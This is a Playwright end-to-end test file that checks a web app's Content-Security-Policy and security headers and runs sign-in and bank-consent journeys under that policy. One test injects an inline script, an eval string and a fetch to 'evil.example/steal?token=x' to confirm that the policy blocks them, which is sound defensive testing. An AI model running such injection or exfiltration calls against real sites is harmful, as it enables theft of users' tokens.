import { readFile } from 'node:fs/promises';
import { test, expect, type APIRequestContext, type Page, type Route } from './support/cspTest.js';
import { FULL_STACK, STACK } from './support/stack.js';
import { BackendApi, signInWithTokens, uniqueEmail, type AuthTokens } from './support/api.js';

// SEC-001. The e2e stack serves the production build with `vite preview`, which sends the
// headers of `dist/_headers` (what Cloudflare Pages sends). Every test of the suite fails on a
// CSP violation (support/cspTest.ts); the journeys below are the ones no other spec walks.
test.skip(!FULL_STACK, 'needs the e2e stack (TEST_ENV=e2e)');

const HEADERS_FILE = new URL('../dist/_headers', import.meta.url);
const API_ORIGIN = new URL(STACK.apiUrl).origin;
const GOOGLE_GSI = 'https://accounts.google.com/gsi/';
const MOCK_BANK_ORIGIN = 'https://mock.gocardless.test';
const STUB_GOOGLE_CREDENTIAL = 'stub-google-id-token';
const CORS = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' };

/** GET /auth/google/config and POST /auth/google/nonce of an API with Google sign-in on. */
async function answerGoogleChallenge(route: Route): Promise<void> {
  if (route.request().method() === 'OPTIONS') {
    await route.fulfill({ status: 204, headers: CORS });

    return;
  }
  const body = route.request().url().endsWith('/config')
    ? { enabled: true, clientId: '000000000000-e2e.apps.googleusercontent.com' }
    : { nonce: 'e2e-nonce-0123456789abcdef' };
  await route.fulfill({
    status: 200,
    headers: CORS,
    contentType: 'application/json',
    body: JSON.stringify(body),
  });
}

/** The `/*` block of a Cloudflare Pages `_headers` file as lower-case name and value pairs. */
async function readPagesHeaders(): Promise<Array<[string, string]>> {
  const lines = (await readFile(HEADERS_FILE, 'utf8')).split('\n');
  expect(lines[0]).toBe('/*');

  return lines
    .slice(1)
    .filter((line) => line.trim() !== '')
    .map((line): [string, string] => {
      const separator = line.indexOf(':');

      return [line.slice(0, separator).trim().toLowerCase(), line.slice(separator + 1).trim()];
    });
}

function directives(csp: string): Map<string, string[]> {
  return new Map(
    csp.split(';').map((part): [string, string[]] => {
      const [name = '', ...sources] = part.trim().split(/\s+/);

      return [name, sources];
    }),
  );
}

/** A signed-in user who may connect a bank: that needs two-factor sign-in on the account. */
async function signInForBank(page: Page, request: APIRequestContext): Promise<AuthTokens> {
  const api = new BackendApi(request);
  const tokens = await api.register(uniqueEmail('csp-bank'));
  await api.enrollTotp(tokens.accessToken);
  await signInWithTokens(page, tokens);

  return tokens;
}

/**
 * The mock connector (BANK_MOCK_ENABLED) hands out a consent URL on a host that does not exist:
 * answer it the way the bank's own page would.
 */
async function answerAsMockBank(route: Route): Promise<void> {
  await route.fulfill({
    status: 200,
    contentType: 'text/html',
    body: '<h1>Mock bank consent</h1>',
  });
}

/**
 * Stands in for Google Identity Services at its real URL: the button hands the page a
 * credential the way Google does after the user picks an account.
 */
const STUB_GIS_SCRIPT = `
window.google = { accounts: { id: {
  initialize: function (options) { this.options = options; },
  renderButton: function (parent) {
    var self = this;
    var button = document.createElement('button');
    button.type = 'button';
    button.textContent = 'Continue with Google';
    button.addEventListener('click', function () {
      self.options.callback({ credential: '${STUB_GOOGLE_CREDENTIAL}' });
    });
    parent.appendChild(button);
  },
} } };
`;

test.describe('security headers of the served build', () => {
  test('sends the headers of dist/_headers on pages, deep links and assets', async ({
    request,
  }) => {
    const expected = await readPagesHeaders();
    expect(expected.map(([name]) => name)).toEqual([
      'content-security-policy',
      'x-frame-options',
      'x-content-type-options',
      'referrer-policy',
      'permissions-policy',
    ]);

    for (const path of ['/', '/login', '/bank/consent/callback', '/theme-boot.js']) {
      const response = await request.get(`${STACK.webUrl}${path}`);
      expect(response.status(), path).toBe(200);
      for (const [name, value] of expected) {
        expect(response.headers()[name], `${name} on ${path}`).toBe(value);
      }
    }
  });

  test('keeps the policy strict: no inline or eval scripts, calls only to the API and Google', async ({
    request,
  }) => {
    const headers = (await request.get(`${STACK.webUrl}/login`)).headers();
    const csp = directives(headers['content-security-policy'] ?? '');

    expect(csp.get('default-src')).toEqual(["'self'"]);
    expect(csp.get('script-src')).toEqual(["'self'", GOOGLE_GSI]);
    expect(csp.get('connect-src')).toEqual(["'self'", API_ORIGIN, GOOGLE_GSI]);
    expect(csp.get('frame-src')).toEqual([GOOGLE_GSI]);
    expect(csp.get('frame-ancestors')).toEqual(["'none'"]);
    expect(csp.get('object-src')).toEqual(["'none'"]);
    expect(csp.get('base-uri')).toEqual(["'self'"]);
    expect(csp.get('form-action')).toEqual(["'self'"]);
    expect(headers['x-content-type-options']).toBe('nosniff');
    expect(headers['referrer-policy']).toBe('strict-origin-when-cross-origin');
    expect(headers['permissions-policy']).toContain('camera=()');
  });
});

test.describe('the policy is enforced', () => {
  test.use({ allowCspViolations: true });

  test('blocks an injected inline script, eval and a call to a foreign origin, and reports each', async ({
    page,
    cspViolations,
  }) => {
    await page.goto('/login');
    await expect(page.getByRole('button', { name: 'Log in' })).toBeVisible();
    // The app itself is clean up to here: whatever is recorded next comes from the attack.
    expect(cspViolations).toEqual([]);

    const outcome = await page.evaluate(async () => {
      const script = document.createElement('script');
      script.textContent = 'window.__pbInjected = true;';
      document.head.appendChild(script);
      // A string timer is eval: the policy has no 'unsafe-eval', so it must never run.
      setTimeout('window.__pbEvaluated = true;', 0);
      const fetchBlocked = await fetch('https://evil.example/steal?token=x').then(
        () => false,
        () => true,
      );

      await new Promise((resolve) => setTimeout(resolve, 100));

      return {
        injected: Reflect.get(window, '__pbInjected') === true,
        evaluated: Reflect.get(window, '__pbEvaluated') === true,
        fetchBlocked,
      };
    });

    expect(outcome).toEqual({
      injected: false,
      evaluated: false,
      fetchBlocked: true,
    });
    await expect
      .poll(() => cspViolations.map((violation) => violation.directive).sort())
      .toEqual(['connect-src', 'script-src', 'script-src-elem']);
    expect(cspViolations.find((v) => v.directive === 'connect-src')?.blockedUri).toContain(
      'evil.example',
    );
  });
});

test.describe('journeys under the production policy', () => {
  test('signs in with an emailed magic link', async ({ page, request }) => {
    const api = new BackendApi(request);
    const email = uniqueEmail('csp-magic');
    await api.register(email);

    await page.goto('/auth/magic-link');
    await page.getByLabel('Email').fill(email);
    await page.getByRole('button', { name: 'Send sign-in link' }).click();
    await expect(page.getByText('Check your email — we sent you a sign-in link.')).toBeVisible();

    const token = await api.magicLinkToken(email);
    await page.goto(`/auth/magic-link?token=${token}`);

    await expect(page).toHaveURL(/\/dashboard$/);
    expect(await page.evaluate(() => localStorage.getItem('pb_access_token'))).not.toBeNull();
  });

  test('loads the Polish messages and the self-hosted font', async ({ page }) => {
    await page.addInitScript(() => {
      localStorage.setItem('pb_locale', 'pl');
    });
    const fontResponse = page.waitForResponse((response) => /\.woff2$/.test(response.url()));
    await page.goto('/login');

    await expect(page.getByRole('button', { name: 'Zaloguj się' })).toBeVisible();
    const font = await fontResponse;
    expect(font.status()).toBe(200);
    expect(new URL(font.url()).origin).toBe(new URL(STACK.webUrl).origin);
    expect(
      await page.evaluate(async () => {
        await document.fonts.ready;

        return Array.from(document.fonts).some((face) => face.status === 'loaded');
      }),
    ).toBe(true);
  });

  test('leaves for the bank, comes back through the consent callback and shows the connection', async ({
    page,
    request,
  }) => {
    await signInForBank(page, request);
    await page.route(`${MOCK_BANK_ORIGIN}/**`, answerAsMockBank);
    // The page leaves for the bank right after this answer, which drops the body: keep a copy.
    const created = { connectionId: '' };
    await page.route(`${STACK.apiUrl}/bank-connections`, async (route) => {
      if (route.request().method() !== 'POST') {
        await route.fallback();

        return;
      }
      const response = await route.fetch();
      const body: { connectionId?: string; id?: string } = await response.json();
      created.connectionId = body.connectionId ?? body.id ?? '';
      await route.fulfill({ response });
    });

    await page.goto('/bank-connections/new');
    await page.getByRole('button', { name: 'PKO BP' }).click();
    await page.getByRole('button', { name: 'Next' }).click();
    await page.getByRole('button', { name: 'Continue to your bank' }).click();
    await expect(page).toHaveURL(
      (url) =>
        url.origin === MOCK_BANK_ORIGIN &&
        url.pathname === '/consent' &&
        url.searchParams.has('ref'),
    );
    expect(new URL(page.url()).searchParams.get('redirect')).toBe(
      `${STACK.webUrl}/bank/consent/callback`,
    );

    expect(created.connectionId).toBeTruthy();
    const connection = created;

    // The bank sends the user back with `code` and `state`; the callback page completes the
    // consent on the API (GET /bank-connections/:id/complete) and opens the connections list.
    const completed = page.waitForResponse((response) =>
      response
        .url()
        .startsWith(`${STACK.apiUrl}/bank-connections/${connection.connectionId}/complete?`),
    );
    await page.goto(
      `/bank/consent/callback?code=mock-code&state=${connection.connectionId}.nonce.mac`,
    );

    expect((await completed).status()).toBe(200);
    await expect(page).toHaveURL(/\/bank-connections\?connected=1$/);
    const listItem = page.getByRole('list', { name: 'Bank connections' }).getByRole('listitem');
    await expect(listItem).toHaveCount(1);
    await expect(listItem.getByRole('heading', { name: /^PKO/ })).toBeVisible();
    await expect(listItem.getByText('Connected', { exact: true })).toBeVisible();
  });

  test('returns to the connections list with an error when the bank reports a refusal', async ({
    page,
    request,
  }) => {
    await signInForBank(page, request);

    await page.goto('/bank/consent/callback?error=access_denied&state=x');

    await expect(page).toHaveURL(/\/bank-connections\?error=consent_failed$/);
    await expect(page.getByRole('main')).toBeVisible();
  });

  // Loads the real Google Identity Services script (network), and never skips: a stub would
  // prove nothing about what Google's code needs from the policy. The API of the e2e stack has
  // no Google client id, so its two Google answers are given here; Google refuses the unknown
  // client id inside its own frame, after the policy has let the script, stylesheet and frame
  // through.
  test('renders the real Google sign-in button', async ({ page }) => {
    await page.route(`${STACK.apiUrl}/auth/google/**`, answerGoogleChallenge);
    const script = page.waitForResponse(`${GOOGLE_GSI}client`);
    const style = page.waitForResponse(`${GOOGLE_GSI}style`);
    const frame = page.waitForRequest((request) => request.url().startsWith(`${GOOGLE_GSI}button`));

    await page.goto('/login');

    expect((await script).status()).toBe(200);
    expect((await style).status()).toBe(200);
    expect((await frame).frame().parentFrame()).toBe(page.mainFrame());
    const slot = page.getByTestId('google-signin');
    await expect(slot.getByRole('button')).toBeVisible();
    await expect
      .poll(async () => (await slot.locator('iframe').getAttribute('src')) ?? '')
      .toContain(`${GOOGLE_GSI}button?`);
    const frameUrl = new URL((await slot.locator('iframe').getAttribute('src')) ?? '');
    expect(`${frameUrl.origin}${frameUrl.pathname}`).toBe(`${GOOGLE_GSI}button`);
    // Password login still works on the same page.
    await expect(page.getByRole('button', { name: 'Log in' })).toBeEnabled();
  });

  // The whole sign-in on the page under the policy: script from Google's URL, the credential
  // callback, POST /auth/google to the API, the session and the dashboard. Google's part (the
  // account chooser and the signed token) cannot run without a real Google account, so the
  // script is the stub above and the API answer to its token is a real session of the e2e
  // backend; the server-side token check has its own backend tests.
  test('completes a Google sign-in and lands on the dashboard', async ({ page, request }) => {
    const tokens = await new BackendApi(request).register(uniqueEmail('csp-google'));
    const signIns: unknown[] = [];
    await page.route(`${GOOGLE_GSI}client`, (route) =>
      route.fulfill({ status: 200, contentType: 'text/javascript', body: STUB_GIS_SCRIPT }),
    );
    await page.route(`${STACK.apiUrl}/auth/google/**`, answerGoogleChallenge);
    await page.route(`${STACK.apiUrl}/auth/google`, async (route) => {
      if (route.request().method() === 'OPTIONS') {
        await route.fulfill({ status: 204, headers: CORS });

        return;
      }
      signIns.push(route.request().postDataJSON());
      await route.fulfill({
        status: 200,
        headers: CORS,
        contentType: 'application/json',
        body: JSON.stringify(tokens),
      });
    });

    await page.goto('/login');
    await page.getByTestId('google-signin').getByRole('button').click();

    await expect(page).toHaveURL(/\/dashboard$/);
    await expect(page.getByText('No active budget plan')).toBeVisible();
    expect(signIns).toEqual([{ idToken: STUB_GOOGLE_CREDENTIAL }]);
    expect(await page.evaluate(() => localStorage.getItem('pb_access_token'))).toBe(
      tokens.accessToken,
    );
  });
});
